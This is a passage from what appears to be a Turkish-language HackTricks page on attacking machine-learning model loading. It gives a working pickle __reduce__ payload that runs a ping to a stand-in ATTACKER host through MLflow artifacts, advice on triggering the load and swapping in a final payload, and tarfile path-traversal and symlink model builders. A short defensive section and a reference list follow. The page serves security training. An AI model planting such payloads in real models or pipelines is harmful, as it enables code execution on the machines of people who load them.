Asgari bir reducer, tüketici yapıtı pickle'dan çıkarır çıkarmaz bir komut yürütebilir. Uyumluluk sorunlarını önlemek için yükü `MLmodel` içinde belirtilen Python sürümüyle oluşturun.<sup>[[17]](#references)[[20]](#references)</sup>

```python
import os
import pickle

class Payload:
    def __reduce__(self):
        return os.system, ("ping -c 1 ATTACKER",)

with open("payload.pkl", "wb") as f:
    pickle.dump(Payload(), f)
```

Tahmin, puanlama veya dağıtım gibi **mevcut modeli yükleyen** işlemi tetikleyin. Önce yeniden eğitmeyin; eğitim, kötü amaçlı yapıtı yeni bir modelle değiştirebilir. Uygulama hatası, istismarın gerçekleşmediğini kanıtlamaz: reducer, kullanılabilir bir model yerine komutun tamsayı çıkış durumunu döndürür. Önce ICMP veya HTTP geri çağrısı gibi gözlemlenebilir bir yan etkiyle başlayın, ardından bunu nihai yükle değiştirin.<sup>[[20]](#references)</sup>

Değerlendirme sırasında, çalıştırma oluşturma iznini başka bir çalıştırmaya ait yapıtların üzerine yazma izninden ayırın. Kimlik doğrulamayı ve çalıştırma başına güncelleme izinlerini gözden geçirin, `python_model.pkl` dosyasındaki beklenmedik değişiklikleri inceleyin ve modelin kaynağını ve bütünlüğünü yürütme sınırının bir parçası olarak ele alın. Mevcut MLflow kodu ayrıca `MLFLOW_ALLOW_PICKLE_DESERIALIZATION=false` ayarını destekler ve cloudpickle verilerini yüklemek yerine koddan oluşturulan model yapıtlarının kullanılmasını önerir.<sup>[[18]](#references)[[19]](#references)[[20]](#references)</sup>

### <span class="translation-source-anchor" id="exposed-model-servers-and-ml-infrastructure"></span>Dışarıya açık model sunucuları ve ML altyapısı

Kötü amaçlı bir modeli yüklemek, ML altyapısında kod çalıştırmanın tek yolu değildir. İş gönderme API'leri, kod doğrulama uç noktaları ve kendi sunucularında barındırılan AI hizmetlerinin model kayıt defterinden model çekmesi, herhangi bir model dosyası olmadan kod yürütülmesine yol açabilir. Bkz. [Dışarıya Açık, Kendi Sunucularında Barındırılan AI Hizmetleri](AI-Exposed-Self-Hosted-AI-Services.md).

## <span class="translation-source-anchor" id="models-to-path-traversal"></span>Modellerde Yol Geçişi

[**Bu blog yazısında**](https://blog.huntr.com/pivoting-archive-slip-bugs-into-high-value-ai/ml-bounties) belirtildiği gibi, farklı yapay zekâ çerçevelerinin kullandığı çoğu model biçimi arşivlere, genellikle de `.zip` dosyalarına dayanır. Bu nedenle, bu biçimleri kötüye kullanarak yol geçişi saldırıları gerçekleştirmek ve modelin yüklendiği sistemdeki rastgele dosyaları okumak mümkün olabilir.<sup>[[16]](#references)</sup>

Örneğin, aşağıdaki kodla yüklendiğinde `/tmp` dizininde bir dosya oluşturacak bir model oluşturabilirsiniz:

```python
import tarfile

def escape(member):
    member.name = "../../tmp/hacked"     # break out of the extract dir
    return member

with tarfile.open("traversal_demo.model", "w:gz") as tf:
    tf.add("harmless.txt", filter=escape)
```

Ya da aşağıdaki kodla yüklendiğinde `/tmp` dizinine sembolik bir bağlantı oluşturacak bir model oluşturabilirsiniz:

```python
import tarfile, pathlib

TARGET  = "/tmp"        # where the payload will land
PAYLOAD = "abc/hacked"

def link_it(member):
    member.type, member.linkname = tarfile.SYMTYPE, TARGET
    return member

with tarfile.open("symlink_demo.model", "w:gz") as tf:
    tf.add(pathlib.Path(PAYLOAD).parent, filter=link_it)
    tf.add(PAYLOAD)                      # rides the symlink
```

### <span class="translation-source-anchor" id="deep-dive-keras-keras-deserialization-and-gadget-hunting"></span>Derinlemesine inceleme: Keras .keras seri durumdan çıkarma ve gadget avı

.keras iç yapısı, Lambda katmanı RCE'si, ≤ 3.8 sürümlerindeki rastgele içe aktarma sorunu ve izin verilenler listesi içindeki düzeltme sonrası gadget keşfi hakkında odaklanmış bir kılavuz için bkz.:


{{#ref}}
keras-model-deserialization-rce-and-gadget-hunting.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [OffSec blogu – "CVE-2024-12029 – InvokeAI'de güvenilmeyen verilerin seri durumdan çıkarılması"](https://www.offsec.com/blog/cve-2024-12029/)
- [2] [InvokeAI yama commit'i 756008d](https://github.com/invoke-ai/invokeai/commit/756008dc5899081c5aa51e5bd8f24c1b3975a59e)
- [3] [Rapid7 Metasploit modülü belgeleri](https://www.rapid7.com/db/modules/exploit/linux/http/invokeai_rce_cve_2024_12029/)
- [4] [PyTorch – torch.load için güvenlik hususları](https://pytorch.org/docs/stable/notes/serialization.html#security)
- [5] [ZDI blogu – CVE-2025-23298 NVIDIA Merlin'de uzaktan kod yürütme elde etme](https://www.thezdi.com/blog/2025/9/23/cve-2025-23298-getting-remote-code-execution-in-nvidia-merlin)
- [6] [ZDI güvenlik duyurusu: ZDI-25-833](https://www.zerodayinitiative.com/advisories/ZDI-25-833/)
- [7] [Transformers4Rec yama commit'i b7eaea5 (PR #802)](https://github.com/NVIDIA-Merlin/Transformers4Rec/pull/802/commits/b7eaea527d6ef46024f0a5086bce4670cc140903)
- [8] [Yama öncesi güvenlik açığı bulunan yükleyici (gist)](https://gist.github.com/zdi-team/56ad05e8a153c84eb3d742e74400fd10.js)
- [9] [Kötü amaçlı kontrol noktası PoC'si (gist)](https://gist.github.com/zdi-team/fde7771bb93ffdab43f15b1ebb85e84f.js)
- [10] [Yama sonrası yükleyici (gist)](https://gist.github.com/zdi-team/a0648812c52ab43a3ce1b3a090a0b091.js)
- [11] [Hugging Face Dönüştürücüleri](https://github.com/huggingface/transformers)
- [12] [Unit 42 – Modern yapay zekâ/ML biçimleri ve kütüphaneleriyle uzaktan kod yürütme](https://unit42.paloaltonetworks.com/rce-vulnerabilities-in-ai-python-libraries/)
- [13] [Hydra instantiate belgeleri](https://hydra.cc/docs/advanced/instantiate_objects/overview/)
- [14] [Hydra engelleme listesi commit'i (RCE uyarısı)](https://github.com/facebookresearch/hydra/commit/4d30546745561adf4e92ad897edb2e340d5685f0)
- [15] [Check Point Research – SQLi'den RCE'ye: LangGraph'ın Checkpointer'ını istismar etme](https://research.checkpoint.com/2026/from-sqli-to-rce-exploiting-langgraphs-checkpointer/)
- [16] [Arşiv Kayması Hatalarını Yüksek Değerli Yapay Zekâ/ML Ödüllerine Dönüştürme](https://blog.huntr.com/pivoting-archive-slip-bugs-into-high-value-ai/ml-bounties)
- [17] [Snyk güvenlik duyurusu ve PyFunc kavram kanıtı – CVE-2024-37054](https://security.snyk.io/vuln/SNYK-PYTHON-MLFLOW-7210300)
- [18] [MLflow kaynağı – PyFunc `model.py`](https://github.com/mlflow/mlflow/blob/master/mlflow/pyfunc/model.py)
- [19] [MLflow REST API – yapıt indirme ve yükleme uç noktaları](https://mlflow.org/docs/latest/api_reference/rest-api.html)
- [20] [0xdf – HTB: SmartHire](https://0xdf.gitlab.io/2026/09/26/htb-smarthire.html)
- [21] [Binarly MLTracer statik tarayıcıdan kaçınma taksonomisi](https://raw.githubusercontent.com/binarly-io/ai-supply-chain-attacks-research/master/MLTracer/evasion.md)
- [22] [Binarly – MLTracer ile kötü amaçlı model tespiti](https://binarly.io/blog/malicious-model-detection-mltracer)
- [23] [PyTorch depolama `_load_from_bytes` uygulaması](https://raw.githubusercontent.com/pytorch/pytorch/main/torch/storage.py)
- [24] [CPython pickle `find_class` uyumluluk eşlemesi](https://raw.githubusercontent.com/python/cpython/main/Lib/pickle.py)
- [25] [CPython `_compat_pickle` içe aktarma eşlemesi](https://raw.githubusercontent.com/python/cpython/main/Lib/_compat_pickle.py)
- [26] [PyTorch torch.load API](https://docs.pytorch.org/docs/stable/generated/torch.load.html)
- [27] [Nginx HTTP erişim modülü: ilk eşleşen izin/ver ret kuralları](https://nginx.org/en/docs/http/ngx_http_access_module.html)
{{#include ../banners/hacktricks-training.md}}
